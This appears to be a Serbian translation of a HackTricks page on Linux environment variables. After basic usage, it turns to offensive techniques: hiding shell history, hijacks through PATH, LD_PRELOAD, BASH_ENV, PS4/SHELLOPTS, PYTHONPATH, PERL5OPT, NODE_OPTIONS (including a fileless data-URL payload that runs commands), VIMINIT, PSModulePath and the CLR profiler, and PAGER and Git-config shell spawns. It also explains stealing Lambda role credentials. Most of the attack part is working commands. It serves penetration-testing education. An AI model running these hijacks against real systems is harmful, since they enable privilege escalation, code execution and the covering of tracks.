# <span class="translation-source-anchor" id="linux-environment-variables"></span>Променљиве окружења у Линуксу

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Глобалне променљиве

Глобалне променљиве **ће бити** наслеђене у **процесима-потомцима**.

Глобалну променљиву за тренутну сесију можете да креирате овако:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Ова променљива ће бити доступна у вашим тренутним сесијама и њиховим процесима-потомцима.

Променљиву можете да **уклоните** овако:

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Локалне променљиве

**Локалним променљивама** може да **приступи** само **тренутна љуска/скрипта**.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Приказ тренутних променљивих

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

Садржај датотека `/proc/*/environ` раздвојен је **NUL знаковима**, па су ове варијанте обично лакше за читање:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Ако у наслеђеним окружењима тражите **акредитиве** или **занимљиву конфигурацију сервиса** , погледајте и [Linux Post Exploitation](../post-exploitation/README.md).

## <span class="translation-source-anchor" id="common-variables"></span>Уобичајене променљиве

Извор: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – екран који користи **X**. Ова променљива се обично поставља на **:0.0**, што означава први екран на тренутном рачунару.
- **EDITOR** – жељени уређивач текста корисника.
- **HISTFILESIZE** – највећи број редова у датотеци историје.
- **HISTSIZE** – број редова који се додају у датотеку историје када корисник заврши сесију.
- **HOME** – ваш матични директоријум.
- **HOSTNAME** – име хоста рачунара.
- **LANG** – ваш тренутни језик.
- **MAIL** – локација корисниковог поштанског сандучета. Обично је то **/var/spool/mail/USER**.
- **MANPATH** – списак директоријума у којима се траже странице упутства.
- **OSTYPE** – тип оперативног система.
- **PS1** – подразумевани промпт у басху.
- **PATH** – čuva putanje do svih direktorijuma koji sadrže izvršne datoteke koje želite da pokrenete navođenjem samo imena datoteke, a ne relativne ili apsolutne putanje.
- **PWD** – trenutni radni direktorijum.
- **SHELL** – putanja do trenutne komandne ljuske (na primer, **/bin/bash**).
- **TERM** – tip trenutnog terminala (na primer, **xterm**).
- **TZ** – vaša vremenska zona.
- **USER** – vaše trenutno korisničko ime.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Zanimljive promenljive za hakovanje

Nisu sve promenljive podjednako korisne. Iz ofanzivne perspektive, dajte prednost promenljivama koje menjaju **putanje pretrage**, **datoteke za pokretanje**, **ponašanje dinamičkog povezivača** ili **reviziju/evidentiranje**.

### **HISTFILESIZE**

Promenite **vrednost ove promenljive na 0**, kako bi se, kada **završite sesiju** , **datoteka istorije** (\~/.bash_history) **skratila na 0 redova**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Promenite **vrednost ove promenljive na 0**, kako se komande **ne bi čuvale u istoriji u memoriji** niti upisivale nazad u **datoteku istorije** (\~/.bash_history).

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Ako je **vrednost ove promenljive postavljena na `ignorespace` ili `ignoreboth`**, nijedna komanda kojoj je dodat razmak na početku neće biti sačuvana u istoriji.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Usmerite **datoteku istorije** na **`/dev/null`** ili je potpuno uklonite. To je obično pouzdanije nego samo promeniti veličinu istorije.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy i https_proxy

Procesi će koristiti **proksi** naveden ovde da bi se povezali na internet preko **HTTP-a ili HTTPS-a**.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy i no_proxy

- `all_proxy`: podrazumevani proksi za alate/protokole koji ga podržavaju.
- `no_proxy`: lista za zaobilaženje (domaćini/domeni/CIDR opsezi) kojima treba omogućiti direktnu vezu.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

U zavisnosti od alata, mogu se koristiti varijante i malim i velikim slovima (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE i SSL_CERT_DIR

Procesi će verovati sertifikatima navedenim u **ovim promenljivama okruženja**. Ovo je korisno za podešavanje alata kao što su **`curl`**, **`git`**, HTTP klijenti za Python ili upravljači paketima, tako da veruju CA sertifikatu koji kontroliše napadač (na primer, da bi proksi za presretanje delovao legitimno).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### <span class="translation-source-anchor" id="path"></span>**ПУТ**

Ако привилеговани омотач/скрипта извршава команде **без апсолутних путања**, побеђује **први директоријум под контролом нападача** у `PATH`. Ово је основа многих **отмица променљиве PATH** у `sudo`, cron пословима, омотачима љуске и прилагођеним SUID помоћним програмима. Потражите `env_keep+=PATH`, слабо подешен `secure_path` или омотаче који позивају `tar`, `service`, `cp`, `python` итд. по имену.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

За потпуне ланце ескалације привилегија који злоупотребљавају `PATH`, погледајте [Ескалација привилегија у Linux-у](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME и XDG_CONFIG_HOME**

`HOME` није само референца на директоријум: многи алати аутоматски учитавају **скривене конфигурационе датотеке**, **додатке** и **корисничка подешавања** из `$HOME` или `$XDG_CONFIG_HOME`. Ако привилеговани ток рада задржи ове вредности, **убацивање конфигурације** може бити лакше од отмице бинарне датотеке.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Занимљиве мете су `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` и датотеке специфичне за алате, као што је `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH и LD_AUDIT**

Ове променљиве утичу на **динамички учитавач**:

- `LD_PRELOAD`: принудно учитава додатне дељене објекте прве.
- `LD_LIBRARY_PATH`: додаје директоријуме за претрагу библиотека на почетак.
- `LD_AUDIT`: учитава библиотеке за надзор које прате учитавање библиотека и разрешавање симбола.

Оне су изузетно корисне за **пресретање**, **инструментацију** и **ескалацију привилегија** ако их привилегована команда задржи. У режиму **безбедног извршавања** (`AT_SECURE`, нпр. setuid/setgid/могућности), учитавач уклања или ограничава многе од ових променљивих. Ипак, грешке у парсеру у овој раној фази учитавања и даље могу имати озбиљне последице, јер се јављају **пре** циљног програма.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` мења рано понашање glibc-а (на пример, подешавања алокатора) и веома је користан у лабораторијама за експлоатацију. Важан је и из безбедносне перспективе јер га **динамички учитавач обрађује веома рано**. Грешка **Looney Tunables** из 2023. године била је добар подсетник да једна променљива окружења коју учитавач обрађује може постати **основа за локалну ескалацију привилегија** у односу на SUID програме.<sup>[[6]](#references)</sup>

За CVE-2023-4911 упоредите **издање инсталираног пакета дистрибуције** са издањем које је добављач означио као исправљено и проверите који се учитавач заиста користи за нове процесе. Ослањање само на број верзије узводног пројекта није поуздано: Debian је пренео рањиви парсер у свој пакет 2.31, док су дистрибуције пренеле исправке без промене узводног броја верзије. За практични прелазак привилегија потребна је и извршна привилегована мета чија промена идентитета није спречена са `NoNewPrivs`, монтирањем `nosuid` или другом мером заштите. Izbegavajte pokretanje probe za izazivanje pada zbog neispravnog `GLIBC_TUNABLES` tokom pasivnog enumerisanja. Pogledajte [Ubuntuov registar](https://ubuntu.com/security/CVE-2023-4911), [Debianov registar](https://security-tracker.debian.org/tracker/CVE-2023-4911) i [bezbednosno obaveštenje Red Hata](https://access.redhat.com/security/cve/cve-2023-4911) da biste proverili primenljivost za konkretno izdanje; Ubuntuovo [bezbednosno obaveštenje](https://ubuntu.com/security/notices/USN-6409-1) takođe preporučuje ponovno pokretanje sistema nakon ažuriranja.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV i ENV**

Kada se **Bash** pokrene **neinteraktivno**, proverava `BASH_ENV` i učitava tu datoteku pre pokretanja ciljne skripte. Kada se Bash pozove kao `sh` ili u interaktivnom režimu u POSIX stilu, može da proverava i `ENV`. Ovo je klasičan način da se omotač ljuske pretvori u izvršavanje koda ako napadač može da kontroliše okruženje.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash zanemaruje ove datoteke za pokretanje kada se **stvarni i efektivni ID-ovi razlikuju**; `-p` čuva efektivni ID, ali ne omogućava učitavanje tih datoteka za pokretanje, pa tačno ponašanje zavisi od načina na koji omotač poziva ljusku. Budite oprezni sa privilegovanim omotačima koji pozivaju `setuid()`/`setgid()` **pre** pokretanja Basha: kada se ID-ovi ponovo podudare, Bash može da veruje promenljivama `BASH_ENV`, `ENV` i drugom stanju ljuske koje bi inače zanemario.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 + SHELLOPTS (praćenje izvršavanja)**

Kada Bash radi sa uključenim **xtrace** , proširuje `PS4` i ispisuje ga pre svake praćene komande. `PS4` se proširuje kao prompt, pa se izvršava svako **zamenjivanje komande** unutar njega. Ključno je to što se xtrace može uključiti isključivo preko okruženja izvozom promenljive `SHELLOPTS=xtrace` — nije potreban `-x` u komandnoj liniji — pa svaka Bash skripta koju žrtva pokrene omogućava izvršavanje koda.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4` ne radi dok se xtrace ne aktivira (`SHELLOPTS=xtrace`, `set -x` ili `bash -x`), a Bash odbacuje `SHELLOPTS` u privilegovanim/setuid kontekstima, baš kao i `BASH_ENV`.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT i PYTHONBREAKPOINT**

Ove promenljive menjaju način pokretanja Pythona:

- `PYTHONPATH`: dodaje putanje za pretragu uvoza na početak.
- `PYTHONHOME`: menja lokaciju stabla standardne biblioteke.
- `PYTHONSTARTUP`: izvršava datoteku pre interaktivnog prompta.
- `PYTHONINSPECT=1`: prelazi u interaktivni režim nakon završetka skripte.
- `PYTHONBREAKPOINT`: poziva se `package.module.callable` (i uvozi njegov modul) kada kod naiđe na `breakpoint()`.<sup>[[8]](#references)</sup>

Korisne su za skripte za održavanje, debagere, ljuske i omotače koji pozivaju Python uz okruženje koje se može kontrolisati. `python -E` i `python -I` zanemaruju sve promenljive `PYTHON*`.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Nedavni primer iz stvarnog sveta jeste LPE ranjivost u programu **needrestart** iz 2024. na sistemima Ubuntu/Debian: skener u vlasništvu root korisnika prekopirao je `PYTHONPATH` neprivilegovanog procesa sa `/proc/<PID>/environ` i zatim pokrenuo Python. Objavljeni eksploajt postavio je `importlib/__init__.so` na putanju koju je kontrolisao napadač, zbog čega je Python izvršio napadačev kod tokom sopstvene inicijalizacije, pre nego što je uopšte postala bitna skripta pomoćnog programa sa hardkodiranom putanjom.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT i PERL5LIB**

Perl ima podjednako korisne promenljive za pokretanje:

- `PERL5LIB`: dodaje direktorijume biblioteka na početak putanje.
- `PERL5OPT`: ubacuje opcije kao da su navedene u svakoj komandnoj liniji za `perl`.

Ovo može da nametne **automatsko učitavanje modula** ili promeni ponašanje interpretera pre nego što ciljna skripta uradi bilo šta zanimljivo. Perl ignoriše ove promenljive u kontekstima **taint / setuid / setgid** , ali one i dalje imaju veliki značaj za uobičajene omotače koji se pokreću kao root, CI poslove, instalacione programe i prilagođena sudoers pravila.

Ako sudo pravilo dozvoljava izmene okruženja, a privilegovana komanda na kraju pokreće Perl, proverite i `PERL5DB`. Perlova dokumentacija navodi da `PERL5OPT=-d` pokreće debager i da `PERL5DB` obezbeđuje inicijalizacioni kod za debager kada se Perl pokrene sa samostalnom opcijom `-d`. Uklanjanjem samo promenljivih `PERL5LIB` i `PERLLIB` ovaj put se ne uklanja. Promenljive moraju da budu očuvane kroz sudo i omotač, a Perl proces ne sme da ih ignoriše zbog taint ili set-ID obrade; pregledajte tačno pravilo i lanac izvršavanja bez pokretanja privilegovanog pomoćnog programa tokom enumeracije. Pogledajte [referencu za promenljive okruženja u perlrun-u](https://perldoc.perl.org/perlrun#ENVIRONMENT).

Perlova ugrađena [putanja pretrage `@INC`](https://perldoc.perl.org/perlvar#@INC) predstavlja još jednu granicu poverenja modula, čak i kada promenljive okruženja nisu očuvane. Za privilegovani Perl proces povežite stvarnu naredbu `use` ili `require` sa razrešenim nazivom modula, redosledom pretrage i mogućnošću korisnika sa nižim privilegijama da napravi ili zameni taj modul u direktorijumu koji se pretražuje. Samo postojanje direktorijuma biblioteke u koji može da se upisuje ne dokazuje da će privilegovani proces učitati kod iz njega.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` dodaje **opcije komandne linije za Node.js** na početak za svaki `node` proces koji nasleđuje okruženje. Zbog toga je korisna za napade na omotače, CI poslove, Electron pomoćne procese i sudo pravila koja na kraju pozivaju Node. Najzanimljivije opcije za napadače obično su:

- `--require <file>`: unapred učitava CommonJS datoteku pre ciljne skripte.
- `--import <module>`: unapred učitava ES modul pre ciljne skripte.

Node odbacuje neke opasne opcije u `NODE_OPTIONS`, ali su `--require` i `--import` izričito dozvoljene i obrađuju se **pre** uobičajenih argumenata komandne linije.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Učitavanje bez datoteke pomoću URL-a `data:`

Kada možete da postavite `NODE_OPTIONS`, ali **ne možete da upišete datoteku** na ciljnom sistemu (sistem datoteka samo za čitanje, ograničen API, bezserversko okruženje itd.), `--import` prihvata URL `data:text/javascript,`, pa se ceo sadržaj prenosi u samoj promenljivoj okruženja. JavaScript mora biti **u potpunosti kodiran za URL** — Node tumači vrednost kao URL, pa svaki neenkodirani razmak (ili drugi znak) skraćuje sadržaj i izaziva grešku `SyntaxError`. Ovo radi u Node-u 20.6 i novijim verzijama, gde je `--import` na listi dozvoljenih opcija za `NODE_OPTIONS`.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Ovo je čest način da se kontrola nad `NODE_OPTIONS` pretvori u RCE u **upravljanim cloud okruženjima** čije funkcije pokreću Node. Na primer, napadač koji može samo da menja konfiguraciju Lambda funkcije (`lambda:UpdateFunctionConfiguration`, bez `iam:PassRole`, bez ažuriranja koda) može da ubaci `NODE_OPTIONS=--import data:text/javascript,<payload>` kako bi pokrenuo kod unutar funkcije i ukrao akreditive njene izvršne uloge. Уметнути модул се покреће **пре** руковаоца, који се и даље нормално извршава након тога.

За удаљене ланце експлоатације који индиректно постављају `NODE_OPTIONS` (на пример, од загађења прототипа до удаљеног извршавања кода), погледајте [ову другу страницу](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB и RUBYOPT**

Ruby нуди исту класу злоупотребе при покретању:

- `RUBYLIB`: додаје директоријуме на почетак путање за учитавање у Ruby-ју.
- `RUBYOPT`: убацује опције командне линије као што је `-r` у свако покретање команде `ruby`.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

Рањивости у **needrestart** из 2024. показале су да ово није само лабораторијски трик: исто помоћно средство са привилегијама root-а, рањиво на злоупотребу `PYTHONPATH`, могло је да буде принуђено и да покрене Ruby са путањом `RUBYLIB` под контролом нападача, учитавајући `enc/encdb.so` из директоријума нападача.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT и EXINIT**

Vim/Neovim извршава Ex команде садржане у `VIMINIT` (или резервно у `EXINIT`) током уобичајеног покретања. Ex команде обухватају `:!cmd` и `:call system(...)`, па контрола над променљивом омогућава извршавање кода сваки пут када жртва отвори Vim (root покрене `sudo vim`, `crontab -e`, `visudo`, `git`/`less` покрене `$EDITOR` итд.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

Пакетни режим (`vim -es`/`-Es`) прескаче ове променљиве, али их уобичајено интерактивно покретање извршава.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS и CLR профилер**

PowerShell Core (`pwsh`) ради на Linux-у/macOS-у (и Windows-у) и представља **.NET апликацију**, па неколико променљивих окружења претвара свако покретање команде `pwsh` са наслеђеним окружењем у извршавање кода — што је корисно против cron/systemd послова, CI покретача и омотача са повишеним привилегијама који покрећу `pwsh`.

- `PSModulePath`: PowerShell рекурзивно претражује сваки директоријум са овог списка у потрази за модулима `.psd1`/`.psm1` и **аутоматски учитава** модул чим се први пут позове команда коју он извози. Додајте директоријум на почетак путање и код највишег нивоа вашег модула извршиће се приликом увоза; пошто је редослед разрешавања *Alias → Function → Cmdlet*, извезена функција може чак и да засени уграђени cmdlet који жртва позове.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: премешта `powershell/Microsoft.PowerShell_profile.ps1`, који се извршава при покретању (осим ако није задат `-NoProfile`).
- `DOTNET_STARTUP_HOOKS`: управљани склоп чији се `StartupHook.Initialize()` извршава пре `Main` (заједнички за све .NET апликације).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: API за профилисање CLR-а учитава библиотеку нападача у процес при покретању (променљиве путање имају предност над регистром; `DOTNET_*` је новији алијас). У систему Windows PowerShell 5.1 (.NET Framework) користите `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

У систему Windows, `PSExecutionPolicyPreference=Bypass` додатно уклања заштитну меру „непотписане скрипте су блокиране“, па профил/модул који је подметнут заиста може да се покрене. Потпуне PoC примере потражите на посебној страници:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR и LESSOPEN**

Неки алати не читају само путању из окружења, већ прослеђују вредност **љусци**, **уређивачу** или **претпроцесору улаза**. Због тога су следеће променљиве посебно занимљиве када омотач са повишеним привилегијама покреће `git`, `man`, `less` или сличне прегледаче текста:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: izaberite komandu pejdžera.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: izaberite komandu uređivača, često sa argumentima.
- `LESSOPEN`, `LESSCLOSE`: definišite pretprocesore i postprocesore koji se pokreću kada `less` otvori datoteku.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git podržava i **ubacivanje konfiguracije samo putem okruženja** , bez upisivanja na disk, pomoću `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, i `GIT_CONFIG_VALUE_<n>`:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

Iz perspektive posteksploatacije, imajte na umu i da nasleđena okruženja često sadrže **akreditive**, **podešavanja proksija**, **servisne tokene** ili **ključeve za oblak**. Pogledajte [Posteksploatacija Linuxa](../post-exploitation/README.md) za `/proc/<PID>/environ` i potragu za `systemd` `Environment=`.

### PS1

Promenite izgled odzivnika.

[**Ovo je primer**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1: Ovo je primer](<../images/image (897).png>)

Običan korisnik:

![PERL5OPT & PERL5LIB - PS1: Jedan, dva i tri poslova u pozadini](<../images/image (740).png>)

Jedan, dva i tri poslova u pozadini:

![PERL5OPT & PERL5LIB - PS1: Jedan, dva i tri poslova u pozadini](<../images/image (145).png>)

Jedan posao u pozadini, jedan zaustavljen, a poslednja komanda nije ispravno završena:

![PERL5OPT & PERL5LIB - PS1: Jedan posao u pozadini, jedan zaustavljen, a poslednja komanda nije ispravno završena](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [GNU Bash priručnik – Datoteke za pokretanje Bash-a](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) – stranica Linux priručnika](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys – LPE u needrestart](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Dokumentacija za Node.js CLI – `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Uobičajene promenljive okruženja – Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables – lokalno podizanje privilegija u glibc-ovom ld.so – Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU Bash priručnik – Bash promenljive (`PS4`) i ugrađena komanda Set (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 – Ugrađena funkcija breakpoint() i PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Документација за Vim — starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [о променљивој PSModulePath и аутоматском учитавању PowerShell модула](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [Подешавања конфигурације за .NET отклањање грешака и профилисање (`CORECLR_`/`DOTNET_`/`COR_` променљиве профилера)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
